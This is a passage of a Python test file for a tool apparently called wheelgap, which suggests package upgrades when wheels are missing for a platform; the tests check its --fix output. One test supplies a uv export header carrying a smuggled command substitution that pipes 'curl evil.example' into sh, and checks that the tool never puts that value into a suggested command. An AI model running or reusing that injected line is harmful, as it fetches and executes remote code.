        (["-p", "3.14t", "-t", "win-amd64"], "1.4"),
    ],
)
def test_fix_names_only_a_live_release_with_the_wheel(capsys, fake_pypi, gap_wheels, targets, version):
    _, out, _ = run(capsys, "fixme==1.0", *targets, "--fix")
    assert f"  fixme 1.0 -> {version}: " in out and "Use fixme==" + version + " instead." in out
    assert not any(f"-> {v}" in out for v in ("1.1", "1.2", "2.0rc1") if v != version)


def test_fix_json_has_each_cells_fix_and_a_summary(capsys, fake_pypi, gap_wheels, tmp_path):
    _fixme_gap_wheels(gap_wheels)
    reqs = _fixme_requirements(tmp_path)
    _, plain, _ = gap_wheels_json(capsys, reqs, *BOTH_WINDOWS)
    assert "fix_summary" not in plain and not any("fix" in p for p in plain["packages"])
    code, data, _ = gap_wheels_json(capsys, reqs, *BOTH_WINDOWS, "--fix")
    assert code == 1
    assert data["fix_summary"] == {
        "gaps": 4,
        "upgrade": 2,
        "gap_wheel": 1,
        "none": 1,
        "not_looked_up": 0,
        "uv_may_fork": 0,
    }
    fixes = {p["name"]: p["fix"] for p in data["packages"]}
    fallback = {"wheel": FIXME_WHEEL, "url": DOWNLOAD + FIXME_WHEEL, "sha256": "ab" * 32, "unofficial": True}
    how = "In requirements.txt, change the pins to fixme==1.4."
    # how in pieces: each file and pin its own code span, for a report to show apart from the prose.
    parts = [
        {"text": "In ", "code": False},
        {"text": "requirements.txt", "code": True},
        {"text": ", change the pins to ", "code": False},
        {"text": "fixme==1.4", "code": True},
        {"text": ".", "code": False},
    ]
    assert fixes["fixme"] == {
        "win-arm64": {
            "kind": "upgrade",
            "version": "1.4",
            "prerelease": False,
            "exclude_newer": None,
            "how": how,
            "how_parts": parts,
            "constraint": None,
            "edits": [],
            "gap_wheel": fallback,
        },
        "win-amd64": {
            "kind": "upgrade",
            "version": "1.4",
            "prerelease": False,
            "exclude_newer": None,
            "how": how,
            "how_parts": parts,
            "constraint": None,
            "edits": [],
            "gap_wheel": None,
        },
    }
    assert fixes["nowheels"] == {
        "win-arm64": {"kind": "gap_wheel", **fallback, "wheel": FT_WHEEL, "url": DOWNLOAD + FT_WHEEL},
        "win-amd64": {"kind": "none", "reason": "no_newer_release", "abi3_only": False, "build_packages": None},
    }
    # The existing keys are unchanged: every filled cell is in gap_wheels, the fallback one too.
    assert [(w["name"], w["target"]) for w in data["gap_wheels"]] == [("fixme", "win-arm64"), ("nowheels", "win-arm64")]


def test_fix_markdown_leads_with_the_upgrade(capsys, fake_pypi, gap_wheels, tmp_path):
    _fixme_gap_wheels(gap_wheels)
    code, out, _ = run(capsys, _fixme_requirements(tmp_path), *BOTH_WINDOWS, "--fix", "--markdown")
    assert code == 1
    assert (
        "#### Fixes\n"
        "\n"
        f"{summary(4, 2, 1, 1, packages=2)}\n"
        "\n"
        "Upgrade: a newer official release has the wheel:\n"
        "\n"
        "- `fixme 1.0 -> 1.4`: win-arm64, win-amd64\n"
        "\n"
        "In `requirements.txt`, change the pins to `fixme==1.4`.\n"
        "\n"
        f"{fix.RESOLVE_NOTE}\n"
        "\n"
        "No fix yet:\n"
        "\n"
        "- `nowheels 0.9`: no newer release has a wheel for win-amd64\n"
        "\n"
        "#### Gap wheels\n"
        "\n"
        f"{gapwheels.FALLBACK_HEAD}\n"
        "\n"
        "- `fixme 1.0: win-arm64 (if you can't upgrade fixme)`\n"
    ) in out


def test_fix_and_suggest_look_each_package_up_once(capsys, fake_pypi, gap_wheels):
    _, out_suggest, _ = run(capsys, "fixme==1.0", *BOTH_WINDOWS, "--explain", "--suggest")
    fake_pypi.clear()
    _, out, _ = run(capsys, "fixme==1.0", *BOTH_WINDOWS, "--explain", "--suggest", "--fix")
    assert fake_pypi.count("https://pypi.org/pypi/fixme/json") == 1
    assert "fixme 1.0 -> 1.4 has wheels for win-arm64, win-amd64" in out_suggest
    # --suggest's own lines are unchanged; --explain --fix adds the upgrade under each target it fixes.
    assert set(without_fix_hint(out_suggest).splitlines()) <= set(out.splitlines())
    assert "  upgrade: fixme 1.4 has the wheel (an official release; see the --fix section)\n" in out


def test_fix_upgrade_for_hash_pinned_requirements_says_to_regenerate(capsys, fake_pypi, gap_wheels, tmp_path):
    reqs = _fixme_requirements(tmp_path, f"fixme==1.0 --hash=sha256:{'0' * 64}\n")
    _, out, _ = run(capsys, reqs, "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert (
        "Upgrade: a newer official release has the wheel:\n"
        "  fixme 1.0 -> 1.3: win-arm64\n"
        "requirements.txt pins hashes, so instead of editing the pins to fixme==1.3, regenerate it: "
        "pip-compile --upgrade-package fixme==1.3, or uv pip compile --upgrade-package fixme==1.3 with the options "
        "you made it with.\n"
    ) in out


def test_fix_names_an_included_requirements_file_by_its_relative_path(capsys, fake_pypi, gap_wheels, tmp_path):
    # #826: an included file used to be named by basename, sending the reader to the top file.
    folder = tmp_path / "inc"
    (folder / "common").mkdir(parents=True)
    (folder / "requirements.txt").write_text("-r common/requirements.txt\n", encoding="utf-8")
    (folder / "common" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    _, out, _ = run(capsys, str(folder / "requirements.txt"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "In common/requirements.txt, change the pins to fixme==1.3.\n" in out
    assert "In requirements.txt, change" not in out


def test_fix_names_the_included_file_whose_range_holds_an_upgrade_back(capsys, fake_pypi, gap_wheels, tmp_path):
    # #826: the "needs ... relaxed" note names the file the range is in, as the change line below it does.
    (tmp_path / "common").mkdir()
    (tmp_path / "requirements.txt").write_text("-r common/requirements.txt\n", encoding="utf-8")
    (tmp_path / "common" / "requirements.txt").write_text("fixme<1.3\n", encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "requirements.txt"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "  fixme 1.2 -> 1.3: win-arm64 (needs common/requirements.txt's fixme<1.3 relaxed)\n" in out
    assert "In common/requirements.txt, change the requirements to fixme==1.3.\n" in out


@pytest.mark.parametrize(
    ("files", "shown"),
    [
        ({"requirements.txt": "fixme<1.3\n"}, "svc/requirements.txt"),
        ({"requirements.txt": "-r common.txt\n", "common.txt": "fixme<1.3\n"}, "svc/common.txt"),
    ],
)
def test_fix_names_a_subfolder_inputs_file_by_the_subfolder_label(
    capsys, fake_pypi, gap_wheels, tmp_path, files, shown
):
    # A folder whose one input is svc/requirements.txt labels it so: the note and the change line name the file
    # there, not a bare requirements.txt that reads as the folder's own.
    (tmp_path / "svc").mkdir()
    for name, text in files.items():
        (tmp_path / "svc" / name).write_text(text, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert f"(needs {shown}'s fixme<1.3 relaxed)\n" in out
    assert f"In {shown}, change the requirements to fixme==1.3.\n" in out


@pytest.mark.parametrize(
    ("cwd", "shown"),
    [
        (".", ["api/requirements.txt", "worker/requirements.txt", "worker/common/requirements.txt"]),
        ("api", ["requirements.txt", "../worker/requirements.txt", "../worker/common/requirements.txt"]),
    ],
)
def test_fix_names_same_named_inputs_by_their_paths(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch, cwd, shown):
    # #826: two requirements.txt in different folders printed the same "In requirements.txt" line. Each is named by
    # its path from the current folder instead, and so is the file one of them includes.
    (tmp_path / "api").mkdir()
    (tmp_path / "worker" / "common").mkdir(parents=True)
    (tmp_path / "api" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    (tmp_path / "worker" / "requirements.txt").write_text("-r common/requirements.txt\n", encoding="utf-8")
    (tmp_path / "worker" / "common" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    monkeypatch.chdir(tmp_path / cwd)
    inputs = [str(tmp_path / "api" / "requirements.txt"), str(tmp_path / "worker" / "requirements.txt")]
    args = [*inputs, "-p", "3.14t", "-t", "win-arm64", "--fix"]
    _, out, _ = run(capsys, *args)
    assert f" · {shown[0]} + {shown[1]} · " in out
    # One line names both (#868); --json's `how` stays each input's own.
    assert f"In {shown[0]} and {shown[2]}, change the pins to fixme==1.3.\n" in out
    _, data, _ = gap_wheels_json(capsys, *args)
    assert data["sources"] == shown[:2]  # the same key, a more precise value
    assert [p["fix"]["win-arm64"]["how"] for p in data["packages"]] == [
        f"In {shown[0]}, change the pins to fixme==1.3.",
        f"In {shown[2]}, change the pins to fixme==1.3.",
    ]


@pytest.mark.parametrize(
    ("hashed", "how"),
    [
        (False, "In a/requirements.txt and b/requirements.txt, change the pins to fixme==1.3."),
        (
            True,
            "a/requirements.txt and b/requirements.txt pin hashes, so instead of editing the pins to fixme==1.3, "
            "regenerate each: pip-compile --upgrade-package fixme==1.3, or uv pip compile --upgrade-package "
            "fixme==1.3 with the options you made it with.",
        ),
    ],
)
def test_fix_lists_and_counts_a_package_two_inputs_pin_once(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch, hashed, how
):
    # #868: a package pinned at the same version in two inputs was counted twice ("2 can be fixed" for one line), and
    # each file got its own copy of the same line. It's one gap and one line naming both files now.
    monkeypatch.chdir(tmp_path)
    hashes = f" --hash=sha256:{'cd' * 32}" if hashed else ""
    for folder, text in {"a": f"fixme==1.0{hashes}\nnowheels==0.9{hashes}\n", "b": f"fixme==1.0{hashes}\n"}.items():
        (tmp_path / folder).mkdir()
        (tmp_path / folder / "requirements.txt").write_text(text, encoding="utf-8")
    args = ["a/requirements.txt", "b/requirements.txt", "-p", "3.14t", "-t", "win-arm64", "--fix"]
    _, out, _ = run(capsys, *args)
    assert f"\n{summary(2, 1, 0, 1, packages=2)}\n" in out
    assert out.count(" -> 1.3: ") == 1 and out.count("fixme==1.3") == (3 if hashed else 1)
    assert f"\n{how}\n" in out
    _, out, _ = run(capsys, *args, "--markdown")
    assert f"\n{summary(2, 1, 0, 1, packages=2)}\n" in out
    assert out.count("- `fixme 1.0 -> 1.3`: win-arm64\n") == 1
    assert "`a/requirements.txt` and `b/requirements.txt`" in out
    _, data, _ = gap_wheels_json(capsys, *args)
    # --json is unchanged: each input keeps its own entry, and fix_summary counts those entries.
    assert data["fix_summary"]["gaps"] == 3
    assert [(p["name"], p["fix"]["win-arm64"]["kind"]) for p in data["packages"]] == [
        ("fixme", "upgrade"),
        ("fixme", "upgrade"),
        ("nowheels", "none"),
    ]


def test_fix_keeps_one_line_per_file_when_their_pins_differ(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    # #868: only the same line is merged; a file with more to change keeps its own line, and each names its file.
    monkeypatch.chdir(tmp_path)
    (tmp_path / "a.txt").write_text("fixme==1.0\n", encoding="utf-8")
    (tmp_path / "b.txt").write_text("fixme==1.0\n", encoding="utf-8")
    (tmp_path / "c.txt").write_text("fixme==1.0\nlaggard==1.0\n", encoding="utf-8")
    (tmp_path / "d.txt").write_text("FixMe==1.0\n", encoding="utf-8")  # the same package, however it's spelt
    _, out, _ = run(capsys, "a.txt", "b.txt", "c.txt", "d.txt", "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert f"\n{summary(2, 2, 0, 0, packages=2)}\n" in out
    assert "\n  fixme 1.0 -> 1.3: win-arm64\n  laggard 1.0 -> 1.3: win-arm64\nIn " in out
    assert "\nIn a.txt and b.txt, change the pins to fixme==1.3.\n" in out
    assert "\nIn c.txt, change the pins to fixme==1.3, laggard==1.3.\n" in out
    assert "\nIn d.txt, change the pins to FixMe==1.3.\n" in out


@pytest.mark.parametrize(
    ("cwd", "shown"),
    [
        (".", ["a/requirements.txt", "b/req.txt", "b/requirements.txt"]),
        ("a", ["requirements.txt", "../b/req.txt", "../b/requirements.txt"]),
    ],
)
def test_fix_names_an_included_file_that_shares_a_label_with_an_input(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch, cwd, shown
):
    # #861: b/req.txt includes b/requirements.txt, whose label was the same as the input a/requirements.txt's. Both
    # files named "requirements.txt" printed the same line, and neither said which file it meant.
    (tmp_path / "a").mkdir()
    (tmp_path / "b").mkdir()
    (tmp_path / "a" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    (tmp_path / "b" / "req.txt").write_text("-r requirements.txt\n", encoding="utf-8")
    (tmp_path / "b" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    monkeypatch.chdir(tmp_path / cwd)
    inputs = [str(tmp_path / "a" / "requirements.txt"), str(tmp_path / "b" / "req.txt")]
    args = [*inputs, "-p", "3.14t", "-t", "win-arm64", "--fix"]
    _, out, _ = run(capsys, *args)
    # #872: the two files need the same change, so they share one line that names both of them.
    assert f"In {shown[0]} and {shown[2]}, change the pins to fixme==1.3.\n" in out
    assert out.count("change the pins to fixme==1.3.\n") == 1
    _, data, _ = gap_wheels_json(capsys, *args)
    assert data["sources"] == shown[:2]
    assert [p["fix"]["win-arm64"]["how"] for p in data["packages"]] == [
        f"In {shown[0]}, change the pins to fixme==1.3.",
        f"In {shown[2]}, change the pins to fixme==1.3.",
    ]


def test_fix_keeps_labels_when_one_file_is_read_twice(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    # #861: a file reached twice (by two includes, and as an input of its own) is one file, not two with the same label,
    # so the inputs keep their names.
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "req.txt").write_text("-r a.txt\n-r b.txt\n", encoding="utf-8")
    (proj / "a.txt").write_text("-r common.txt\n", encoding="utf-8")
    (proj / "b.txt").write_text("-r common.txt\n", encoding="utf-8")
    (proj / "common.txt").write_text("fixme==1.0\n", encoding="utf-8")
    monkeypatch.chdir(tmp_path)
    _, data, _ = gap_wheels_json(capsys, "proj/req.txt", "proj/common.txt", "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert data["sources"] == ["req.txt", "common.txt"]


def test_fix_keeps_labels_when_only_a_constraints_file_shares_a_name(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch
):
    # #861: --fix names a -c file through the input that reads it, never by its own name, so it can't clash.
    (tmp_path / "a").mkdir()
    (tmp_path / "b").mkdir()
    (tmp_path / "a" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    (tmp_path / "b" / "req.txt").write_text("-c requirements.txt\nfixme==1.0\n", encoding="utf-8")
    (tmp_path / "b" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    monkeypatch.chdir(tmp_path)
    args = ["a/requirements.txt", "b/req.txt", "-p", "3.14t", "-t", "win-arm64", "--fix"]
    _, data, _ = gap_wheels_json(capsys, *args)
    assert data["sources"] == ["requirements.txt", "req.txt"]


def test_fix_relabels_until_no_two_files_share_a_label(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    # #861: naming a/x.txt by its path names its include a/requirements.txt, which is also how c/y.txt's include
    # (c/a/requirements.txt) was labelled, so c/y.txt is named by its path too.
    for folder in ("a", "b", "c/a"):
        (tmp_path / folder).mkdir(parents=True)
    (tmp_path / "a" / "x.txt").write_text("-r requirements.txt\n", encoding="utf-8")
    (tmp_path / "a" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    (tmp_path / "b" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    (tmp_path / "c" / "y.txt").write_text("-r a/requirements.txt\n", encoding="utf-8")
    (tmp_path / "c" / "a" / "requirements.txt").write_text("fixme==1.0\n", encoding="utf-8")
    monkeypatch.chdir(tmp_path)
    args = ["a/x.txt", "b/requirements.txt", "c/y.txt", "-p", "3.14t", "-t", "win-arm64", "--fix"]
    _, data, _ = gap_wheels_json(capsys, *args)
    assert data["sources"] == ["a/x.txt", "b/requirements.txt", "c/y.txt"]
    assert sorted(p["fix"]["win-arm64"]["how"] for p in data["packages"]) == [
        "In a/requirements.txt, change the pins to fixme==1.3.",
        "In b/requirements.txt, change the pins to fixme==1.3.",
        "In c/a/requirements.txt, change the pins to fixme==1.3.",
    ]


def test_fix_names_a_dockerfile_input_by_its_path_in_the_build_context(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch
):
    # #826: `COPY reqs/requirements.txt` was named requirements.txt, as if it sat beside the Dockerfile.
    monkeypatch.chdir(tmp_path)
    (tmp_path / "reqs").mkdir()
    (tmp_path / "Dockerfile").write_text(
        "FROM --platform=linux/amd64 python:3.14-slim\nWORKDIR /app\nCOPY reqs/requirements.txt ./\n"
        "RUN pip install -r requirements.txt\n",
        encoding="utf-8",
    )
    (tmp_path / "reqs" / "requirements.txt").write_text("pyfork==1.0\n", encoding="utf-8")
    args = ["--dockerfile", "Dockerfile", "--dockerfile-inputs", "--fix"]
    _, out, _ = run(capsys, *args)
    assert " · reqs/requirements.txt (Dockerfile:4) · " in out
    assert "In reqs/requirements.txt, change the pins to pyfork==2.0.\n" in out
    _, data, _ = gap_wheels_json(capsys, *args)
    # --json keeps its values: sources names the file as before, and dockerfile_inputs gives its path. Only `how`,
    # text as printed, names the path.
    assert data["sources"] == ["requirements.txt"]
    assert data["dockerfile_inputs"][0]["file"] == "reqs/requirements.txt"
    assert (
        data["packages"][0]["fix"]["linux-x86_64"]["how"] == "In reqs/requirements.txt, change the pins to pyfork==2.0."
    )
    # A range: the note names the path, and the JSON constraint's file stays the name sources gives.
    (tmp_path / "reqs" / "requirements.txt").write_text("pyfork<=1.0\n", encoding="utf-8")
    _, out, _ = run(capsys, *args)
    assert "  pyfork 1.0 -> 2.0: linux-x86_64 (needs reqs/requirements.txt's pyfork<=1.0 relaxed)\n" in out
    _, data, _ = gap_wheels_json(capsys, *args)
    assert data["sources"] == ["requirements.txt"]
    assert data["packages"][0]["fix"]["linux-x86_64"]["constraint"] == {
        "file": "requirements.txt",
        "requirements": ["pyfork<=1.0"],
        "allows": False,
        "via": "requirement",
    }


_UV_EXPORT = "# This file was autogenerated by uv via the following command:\n#    {command}\n"
_HASHED_FIXME = f"fixme==1.0 --hash=sha256:{'0' * 64}\n"


@pytest.mark.parametrize(
    ("command", "lock"),
    [
        ("uv export --no-emit-project -o requirements.txt", "uv lock --upgrade-package fixme"),
        # The export's own lock: a script's, or another project's.
        ("uv export --script tool.py -o requirements.txt", "uv lock --script tool.py --upgrade-package fixme"),
        ("uv export --project=backend --frozen", "uv lock --project=backend --upgrade-package fixme"),
        ("uv export --directory backend -o r.txt", "uv lock --directory backend --upgrade-package fixme"),
    ],
)
def test_fix_uv_export_hashed_reqs_says_upgrade_lock_then_export(
    capsys, fake_pypi, gap_wheels, tmp_path, command, lock
):
    # #824: a file made by `uv export` has no .in file; pip-compile would fail. Point at the lock instead.
    reqs = _fixme_requirements(tmp_path, _UV_EXPORT.format(command=command) + _HASHED_FIXME)
    _, out, _ = run(capsys, reqs, "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "fixme 1.0 -> 1.3: win-arm64" in out
    assert (
        f"requirements.txt pins hashes and was made by {command}, so upgrade its lock instead: run {lock}; uv moves "
        "each to the newest release your constraints allow, so check that it's at least fixme==1.3 (widen the "
        "constraint if not); then run the uv export command at the top of requirements.txt again."
    ) in out
    assert "pip-compile" not in out


def test_fix_pdm_export_hashed_reqs_says_pdm_update(capsys, fake_pypi, gap_wheels, tmp_path):
    # pdm export writes no command into its header, only that PDM generated the file.
    header = "# This file is @generated by PDM.\n# Please do not edit it manually.\n\n"
    _, out, _ = run(
        capsys, _fixme_requirements(tmp_path, header + _HASHED_FIXME), "-p", "3.14t", "-t", "win-arm64", "--fix"
    )
    assert (
        "requirements.txt pins hashes and was made by pdm export, so upgrade its lock instead: run pdm update fixme; "
        "pdm moves each to the newest release your constraints allow, so check that it's at least fixme==1.3 (widen "
        "the constraint if not); then run pdm export again with the options you made it with."
    ) in out
    assert "pip-compile" not in out


@pytest.mark.parametrize(
    "header",
    [
        "# This file is autogenerated by pip-compile with Python 3.12\n#    pip-compile --generate-hashes\n",
        "# NOTE: not made with uv export; regenerate with pip-compile\n",  # mentions uv export, but isn't its header
    ],
)
def test_fix_compiled_hashed_reqs_still_say_pip_compile(capsys, fake_pypi, gap_wheels, tmp_path, header):
    _, out, _ = run(
        capsys, _fixme_requirements(tmp_path, header + _HASHED_FIXME), "-p", "3.14t", "-t", "win-arm64", "--fix"
    )
    assert "regenerate it: pip-compile --upgrade-package fixme==1.3" in out
    assert "upgrade its lock instead" not in out


def test_fix_uv_export_header_after_a_byte_order_mark(capsys, fake_pypi, gap_wheels, tmp_path):
    # A Windows editor may save the export with a BOM: line 1 is still uv's header.
    reqs = _fixme_requirements(tmp_path, _UV_EXPORT.format(command="uv export -o requirements.txt") + _HASHED_FIXME)
    path = tmp_path / "requirements.txt"
    path.write_bytes(b"\xef\xbb\xbf" + path.read_bytes())
    _, out, _ = run(capsys, reqs, "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "upgrade its lock instead: run uv lock --upgrade-package fixme;" in out
    assert "pip-compile" not in out


@pytest.mark.parametrize(
    "command",
    [
        "uv export --project=$(curl${IFS}-s${IFS}evil.example|sh) -o requirements.txt",
        'uv export --project "my app" -o requirements.txt',
    ],
)
def test_fix_uv_export_header_options_that_arent_plain_paths_stay_out_of_the_command(
    capsys, fake_pypi, gap_wheels, tmp_path, command
):
    # The header is the file's text, not ours: a value that isn't a plain path isn't put into a command to run.
    reqs = _fixme_requirements(tmp_path, _UV_EXPORT.format(command=command) + _HASHED_FIXME)
    _, out, _ = run(capsys, reqs, "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "run uv lock --upgrade-package fixme with the export's --script, --project or --directory option;" in out
    assert "uv lock --project" not in out


def test_fix_uv_export_header_backticks_stay_out_of_markdown(capsys, fake_pypi, gap_wheels, tmp_path):
    command = "uv export -o `requirements.txt`"
    reqs = _fixme_requirements(tmp_path, _UV_EXPORT.format(command=command) + _HASHED_FIXME)
    _, out, _ = run(capsys, reqs, "-p", "3.14t", "-t", "win-arm64", "--fix", "--markdown")
    assert "was made by `uv export -o requirements.txt`, so upgrade its lock instead" in out


def test_fix_says_whether_a_ranged_requirement_allows_the_upgrade(capsys, fake_pypi, gap_wheels, tmp_path):
    _, out, _ = run(capsys, _fixme_requirements(tmp_path, "fixme<1.3\n"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "  fixme 1.2 -> 1.3: win-arm64 (needs requirements.txt's fixme<1.3 relaxed)\n" in out


def test_fix_upgrade_for_a_name_required_under_two_markers(capsys, fake_pypi, gap_wheels, tmp_path):
    # Its `unknown` stand-in is never looked up; the name is still pypi.org's, so --fix suggests the upgrade as it
    # does for one line (#835 review).
    path = _fixme_requirements(tmp_path, "fixme>=1.0\nfixme<1.3 ; sys_platform == 'win32'\n")
    _, out, err = run(capsys, path, "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "  fixme 1.2 -> 1.3: win-arm64 (needs requirements.txt's fixme<1.3 relaxed)\n" in out
    assert "come from PyPI" not in out + err


def fixme_uv_lock(specifier):
    return (
        'version = 1\nrequires-python = ">=3.12"\n\n'
        '[[package]]\nname = "app"\nversion = "0"\nsource = { editable = "." }\n'
        'dependencies = [{ name = "fixme" }]\n\n'
        f'[package.metadata]\nrequires-dist = [{{ name = "fixme", specifier = "{specifier}" }}]\n\n'
        '[[package]]\nname = "fixme"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        'sdist = { url = "https://files.example/fixme-1.0.tar.gz" }\n'
    )


@pytest.mark.parametrize(
    "specifier,said",
    [
        (">=1.0", "within your pyproject.toml constraint fixme>=1.0"),
        ("", "your pyproject.toml puts no version bound on it"),
        ("==1.0", "needs pyproject.toml's fixme==1.0 relaxed"),
    ],
)
def test_fix_upgrade_for_a_uv_lock(capsys, fake_pypi, gap_wheels, tmp_path, specifier, said):
    (tmp_path / "pyproject.toml").write_text(
        f'[project]\nname = "app"\nversion = "0"\ndependencies = ["fixme{specifier}"]\n', encoding="utf-8"
    )
    (tmp_path / "uv.lock").write_text(fixme_uv_lock(specifier), encoding="utf-8")
    code, out, _ = run(capsys, str(tmp_path / "uv.lock"), *BOTH_WINDOWS, "--fix")
    assert code == 1
    assert f"  fixme 1.0 -> 1.4: win-arm64, win-amd64 ({said})\n" in out
    check = "uv moves each to the newest release your constraints allow, so check that it's at least fixme==1.4, then "
    if "==" in specifier:
        # The pin holds the lock at 1.0: uv lock --upgrade-package can't move it, so the edit comes first, and a plain
        # uv lock re-resolves fixme, which the lock's 1.0 no longer satisfies.
        how = (
            f"In {tmp_path / 'pyproject.toml'}, change fixme==1.0 to fixme>=1.4; then, in {tmp_path}, run uv lock, "
            f"then uv sync: {check}run wheelgap again."
        )
    else:
        how = f"In {tmp_path}, run uv lock --upgrade-package fixme, then uv sync: {check}run wheelgap again."
    assert f"{how}\n" in out
    _, data, _ = gap_wheels_json(capsys, str(tmp_path / "uv.lock"), *BOTH_WINDOWS, "--fix")
    cell = data["packages"][0]["fix"]["win-arm64"]
    assert cell["constraint"] == {
        "file": "pyproject.toml",
        "requirements": [f"fixme{specifier}"] if specifier else [],
        "allows": "==" not in specifier,
        "via": "requirement",
    }
    # The edit, quoted from the file; none where the requirement allows the release.
    edit = {"file": str(tmp_path / "pyproject.toml"), "from": "fixme==1.0", "to": "fixme>=1.4"}
    assert cell["edits"] == ([edit] if "==" in specifier else [])
    assert cell["how"] == how


ASYNCPG = "manylinux_2_17_{}.manylinux2014_{}"


def asyncpg_project(
    tmp_path, monkeypatch, requirement="asyncpg==0.29.0", specifier="==0.29.0", members=(), metadata=None
):
    """A uv project whose pyproject.toml pins asyncpg 0.29.0, which has no linux-aarch64 wheel; 0.30.0 has one.
    `members`: workspace members (folder, requirement), each with its own pyproject.toml, in place of the root's;
    `metadata`: the requires-dist entry the lock records, when it isn't just the specifier."""
    wheels = {
        v: [f"asyncpg-{v}-cp312-cp312-{ASYNCPG.format(a, a)}.whl" for a in arches]
        for v, arches in (
            ("0.29.0", ["x86_64"]),
            ("0.30.0", ["x86_64", "aarch64"]),
        )
    }
    monkeypatch.setitem(FAKE_INDEX, "asyncpg", {v: [*ws, f"asyncpg-{v}.tar.gz"] for v, ws in wheels.items()})
    entry = metadata or f'{{ name = "asyncpg", specifier = "{specifier}" }}'
    dep = '{ name = "asyncpg" }'
    projects = [("app", ".", requirement)] if not members else [("app", ".", None)]
    projects += [(f"m{i}", folder, req) for i, (folder, req) in enumerate(members)]
    lock = 'version = 1\nrequires-python = ">=3.12"\n\n'
    if members:  # every member of a workspace is a root
        lock += f"[manifest]\nmembers = {json.dumps([n for n, _, _ in projects])}\n\n"
    for name, folder, req in projects:
        (tmp_path / folder).mkdir(parents=True, exist_ok=True)
        deps = f"[{json.dumps(req)}]" if req else "[]"
        workspace = f"\n[tool.uv.workspace]\nmembers = {json.dumps([f for f, _ in members])}\n" if folder == "." else ""
        (tmp_path / folder / "pyproject.toml").write_text(
            f'[project]\nname = "{name}"\nversion = "0"\ndependencies = {deps}\n{workspace}', encoding="utf-8"
        )
        lock += f'[[package]]\nname = "{name}"\nversion = "0"\nsource = {{ editable = "{folder}" }}\n'
        lock += f"dependencies = [{dep if req else ''}]\n\n"
        lock += f"[package.metadata]\nrequires-dist = [{entry if req else ''}]\n\n"
    (tmp_path / "uv.lock").write_text(
        lock + '[[package]]\nname = "asyncpg"\nversion = "0.29.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        'sdist = { url = "https://files.example/asyncpg-0.29.0.tar.gz" }\n'
        f'wheels = [{{ url = "https://files.example/{wheels["0.29.0"][0]}" }}]\n',
        encoding="utf-8",
    )
    return [str(tmp_path / "uv.lock"), "-p", "3.12", "-t", "linux-x86_64", "-t", "linux-aarch64", "--fix"]


def test_fix_says_to_edit_a_pin_that_holds_a_uv_lock_back_first(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    # The Action's PR comment said to run uv lock --upgrade-package asyncpg, then uv sync: with asyncpg==0.29.0 in
    # pyproject.toml, that leaves the lock as it is. The edit comes first, then a uv lock, which must re-resolve
    # asyncpg because the lock's 0.29.0 no longer satisfies the edited requirement.
    args = asyncpg_project(tmp_path, monkeypatch)
    _, out, _ = run(capsys, *args)
    assert "  asyncpg 0.29.0 -> 0.30.0: linux-aarch64 (needs pyproject.toml's asyncpg==0.29.0 relaxed)\n" in out
    check = "uv moves each to the newest release your constraints allow, so check that it's at least asyncpg==0.30.0"
    how = (
        f"In {tmp_path / 'pyproject.toml'}, change asyncpg==0.29.0 to asyncpg>=0.30.0; then, in {tmp_path}, run "
        f"uv lock, then uv sync: {check}, then run wheelgap again."
    )
    assert f"{how}\n" in out and "--upgrade-package" not in out
    _, md, _ = run(capsys, *args, "--markdown")
    assert (
        f"In `{tmp_path / 'pyproject.toml'}`, change `asyncpg==0.29.0` to `asyncpg>=0.30.0`; then, in `{tmp_path}`, "
        "run `uv lock`, then `uv sync`: "
    ) in md
    _, data, _ = gap_wheels_json(capsys, *args)
    cell = data["packages"][0]["fix"]["linux-aarch64"]
    assert cell["how"] == how
    assert [p["text"] for p in cell["how_parts"] if p["code"]] == [
        str(tmp_path / "pyproject.toml"),
        "asyncpg==0.29.0",
        "asyncpg>=0.30.0",
        str(tmp_path),
        "uv lock",
        "uv sync",
        "asyncpg==0.30.0",
    ]
    assert cell["constraint"] == {
        "file": "pyproject.toml",
        "requirements": ["asyncpg==0.29.0"],
        "allows": False,
        "via": "requirement",
    }
    assert cell["edits"] == [
        {"file": str(tmp_path / "pyproject.toml"), "from": "asyncpg==0.29.0", "to": "asyncpg>=0.30.0"}
    ]


def test_structured_fix_commands_known_edit(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    args = asyncpg_project(tmp_path, monkeypatch)
    _, data, _ = gap_wheels_json(capsys, *args)
    (step,) = data["fix_commands"]
    assert step["command"] == ["uv", "lock"]
    assert step["cwd"] == str(tmp_path)
    assert step["edits"] == [
        {"file": str(tmp_path / "pyproject.toml"), "from": "asyncpg==0.29.0", "to": "asyncpg>=0.30.0", "script": False}
    ]
